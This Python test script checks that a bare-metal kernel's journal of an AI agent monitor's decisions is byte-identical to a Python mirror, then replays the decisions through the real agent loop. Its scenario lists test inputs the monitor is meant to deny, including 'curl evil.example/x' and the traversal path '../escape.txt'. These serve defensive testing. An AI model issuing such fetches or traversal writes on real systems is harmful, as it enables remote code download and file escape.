"""Days 11-12: the byte-diff oracle — two kernels, one contract.

The metal image runs the canned scenario on QEMU; a Python mirror writes
the same scenario through the FROZEN kernel's own `Ledger`, deciding each
intent with the real `decide()`. The two journals must be BYTE-IDENTICAL.

What that proves, exactly: the metal's envelopes, hashes, timestamps,
decision reasons and record order are the Python contract's. What the
mirror hand-writes rather than produces: the `effect.executed` receipts
— they use the metal's own `write_console` convention (the metal has no
effector), so they are an agreement about the scenario's shape, not
something the Python agent loop emitted.

`anchor_to_agent_loop` closes that gap from the host side, with no QEMU:
it replays a metal journal's proposed intents through the real `Agent`
loop and requires every admission, denial and reason to match, record
for record. It runs here after the byte-diff, and in the test-suite
against the metal logs committed with the repository.

Needs the dev rig (nightly Rust with build-std, QEMU on PATH or
QEMU_PATH_OVERRIDE). `tools/host_contract.py` checks the kernel's pure
functions on any host with stable cargo.
"""
import json
import os
import sys
import tempfile

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(REPO, "src"))
sys.path.insert(0, os.path.join(REPO, "metal", "tools"))

BASE_MS = 1_760_000_000_000
RUN_ID = "metal"
GOAL = "witness the monitor on metal"
ALLOW = ["echo"]

# Every decision the port makes: an admitted and a denied command, and
# write_file paths for each rule (traversal, the safe set, the length
# limit — the port used to admit the last two where Python denied).
SCENARIO = [
    ("run_command", ["echo", "hello", "metal"]),
    ("run_command", ["curl", "evil.example/x"]),
    ("write_file", "../escape.txt"),
    ("write_file", "notes~1.txt"),
    ("write_file", "x" * 513),
    ("write_file", "note.txt"),
]
# a proposer's real text: non-ASCII, a quote, a backslash
FINAL = "done — the monitor “decides”, not the proposer \\ note.txt"


def mirror_journal(path, scenario=SCENARIO, final=FINAL):
    from ledger import Ledger, LogicalClock
    from monitor import decide
    led = Ledger(path, clock=LogicalClock(BASE_MS)).open()

    def finish(payload_type, payload):
        led.append(payload_type, payload)

    finish("run.started", {"capabilities": {}, "goal": GOAL, "run_id": RUN_ID})
    n = 0
    for kind, arg in scenario:
        n += 1
        iid = f"intent-{n}"
        if kind == "run_command":
            finish("intent.proposed", {
                "intent": {"argv": arg, "kind": "run_command"},
                "intent_id": iid, "run_id": RUN_ID})
            v = decide({"kind": "run_command", "argv": arg},
                       {"allow_commands": ALLOW})
            if v["decision"] == "admit":
                finish("intent.admitted", {
                    "capability": v["capability"], "intent_id": iid,
                    "reason": v["reason"], "run_id": RUN_ID})
                nbytes = sum(len(w) + 1 for w in arg)
                finish("effect.executed", {
                    "intent_id": iid,
                    "receipt": {"bytes": nbytes, "kind": "write_console"},
                    "run_id": RUN_ID})
            else:
                finish("intent.denied", {
                    "intent_id": iid, "reason": v["reason"],
                    "run_id": RUN_ID})
        else:
            finish("intent.proposed", {
                "intent": {"kind": "write_file", "path": arg},
                "intent_id": iid, "run_id": RUN_ID})
            v = decide({"kind": "write_file", "path": arg}, {})
            if v["decision"] == "admit":
                finish("intent.admitted", {
                    "capability": v["capability"], "intent_id": iid,
                    "reason": v["reason"], "run_id": RUN_ID})
                finish("effect.executed", {
                    "intent_id": iid,
                    "receipt": {"bytes": len(arg), "kind": "write_console"},
                    "run_id": RUN_ID})
            else:
                finish("intent.denied", {
                    "intent_id": iid, "reason": v["reason"],
                    "run_id": RUN_ID})
    finish("run.finished", {"answer": final, "run_id": RUN_ID})
    with open(path, encoding="utf-8") as f:
        lines = [l for l in f.read().split("\n") if l]
    led.close()
    return lines


def commands(scenario=SCENARIO, final=FINAL):
    cmds = ["BEGIN"]
    for kind, arg in scenario:
        if kind == "run_command":
            cmds.append("INTENT run_command " + " ".join(arg))
        else:
            cmds.append("INTENT write_file " + arg)
    cmds.append("FINAL " + final)
    return cmds


def journal_lines(log_path):
    """The JOURNAL lines of a metal console log, as raw JSON strings."""
    with open(log_path, encoding="utf-8", errors="replace") as f:
        return [line[len("JOURNAL "):].rstrip("\r")
                for line in f.read().split("\n")
                if line.startswith("JOURNAL ")]


def anchor_to_agent_loop(lines, allow=ALLOW):
    """Host-side, no QEMU: does the real Agent loop make the decisions a
    metal journal says were made?

    Every record must be JSON in canonical bytes, the records must chain
    (the Python ledger's own verify), and then the proposed intents —
    taken from the metal journal itself, so this fits a canned run or a
    live one — are replayed through the real loop under the same
    command allowance. Each admission, denial, capability, reason and
    effect record must match, in order. (Receipt CONTENT is not compared:
    the metal has no effector and journals its `write_console`
    convention.) Returns a list of problems; empty = the anchor holds.
    """
    from ledger import verify_chain
    from protocol import canonicalize
    problems = []
    records = []
    for i, line in enumerate(lines):
        try:
            record = json.loads(line)
        except ValueError as e:
            problems.append(f"record {i} is not JSON ({e}): {line[-60:]!r}")
            continue
        if canonicalize(record).decode("utf-8") != line:
            problems.append(f"record {i} is not in canonical bytes")
        records.append(record)
    if problems:
        return problems
    try:
        verify_chain(records)
    except Exception as e:  # noqa: BLE001 — the anchor reports it
        problems.append(f"the records do not chain under the Python "
                        f"ledger: {e}")
        return problems
    types = [r["type"] for r in records]
    if types[:1] != ["run.started"] or types[-1:] != ["run.finished"]:
        problems.append(f"the journal does not run from run.started to "
                        f"run.finished: {types}")
        return problems
    replay = [r["payload"]["intent"] for r in records
              if r["type"] == "intent.proposed"]
    with tempfile.TemporaryDirectory() as tmp:
        from agent import Agent
        from ledger import LogicalClock
        from model import CannedModel
        steps = [{"kind": "intent", "intent": intent} for intent in replay]
        steps.append({"kind": "final", "answer": records[-1]["payload"]
                      .get("answer")})
        agent = Agent(os.path.join(tmp, "journal.jsonl"), RUN_ID, GOAL,
                      {"allow_commands": list(allow)},
                      CannedModel(steps), tmp, clock=LogicalClock(BASE_MS))
        try:
            agent.run()
        finally:
            agent.journal.close()
        loop = list(agent.journal.records)
    keep = ("intent.proposed", "intent.admitted", "intent.denied",
            "effect.executed")
    mine = [(r["type"], r["payload"]) for r in records if r["type"] in keep]
    theirs = [(r["type"], r["payload"]) for r in loop if r["type"] in keep]
    if [t for t, _ in mine] != [t for t, _ in theirs]:
        problems.append(f"the real loop's record sequence differs from the "
                        f"metal's: {[t for t, _ in theirs]} vs "
                        f"{[t for t, _ in mine]}")
    for i, ((my_type, my), (their_type, their)) in enumerate(
            zip(mine, theirs)):
        fields = ("intent", "intent_id") if my_type == "intent.proposed" \
            else ("capability", "intent_id", "reason")
        if my_type == "effect.executed":
            fields = ("intent_id",)
        for field in fields:
            if my.get(field) != their.get(field):
                problems.append(
                    f"record {i} ({my_type}) {field}: metal says "
                    f"{my.get(field)!r}, the real loop {their.get(field)!r}")
    return problems


def main():
    from metal_drive_lib import drive
    tmp = os.environ.get("TEMP", "/tmp")
    metal_log = os.path.join(tmp, "day1112-metal.log")
    code, text = drive(commands(), metal_log)
    metal_lines = [l[len("JOURNAL "):].rstrip("\r")
                   for l in text.split("\n")
                   if l.startswith("JOURNAL ")]
    mirror_path = os.path.join(tmp, "day1112-mirror.jsonl")
    if os.path.exists(mirror_path):
        os.remove(mirror_path)  # the Ledger resumes existing journals
    mirror_lines = mirror_journal(mirror_path)

    print(f"metal journal:  {len(metal_lines)} records")
    print(f"python mirror: {len(mirror_lines)} records")
    if len(metal_lines) == 0:
        print("--- metal console dump (first 800 chars) ---")
        print(text[:800])
        print("--- qemu exit code:", code, "---")
        err = metal_log + ".qemu-stderr"
        if os.path.exists(err):
            print("--- qemu stderr (first 500) ---")
            print(open(err, errors="replace").read()[:500])
    if len(metal_lines) != len(mirror_lines):
        print("ORACLE: FAIL (record count)")
        return 1
    diffs = 0
    for i, (m, p) in enumerate(zip(metal_lines, mirror_lines)):
        if m != p:
            diffs += 1
            if diffs <= 3:
                print(f"seq {i} METAL : {m[:120]}")
                print(f"seq {i} PYTHON: {p[:120]}")
    if diffs:
        print(f"ORACLE: FAIL ({diffs} differing records)")
        return 1
    # identical bytes, record for record — and the chain verifies too
    records = [json.loads(l) for l in metal_lines]
    from ledger import verify_chain
    verify_chain(records)
    anchor = anchor_to_agent_loop(metal_lines)
    for problem in anchor[:5]:
        print("ANCHOR:", problem)
    if anchor:
        print("ORACLE: FAIL (the real agent loop does not make these "
              "decisions)")
        return 1
    print("ORACLE: PASS — metal and Python journals are BYTE-IDENTICAL, "
          f"{len(records)} records, chain verified; every decision is the "
          f"real agent loop's")
    return 0


if __name__ == "__main__":
    sys.exit(main())
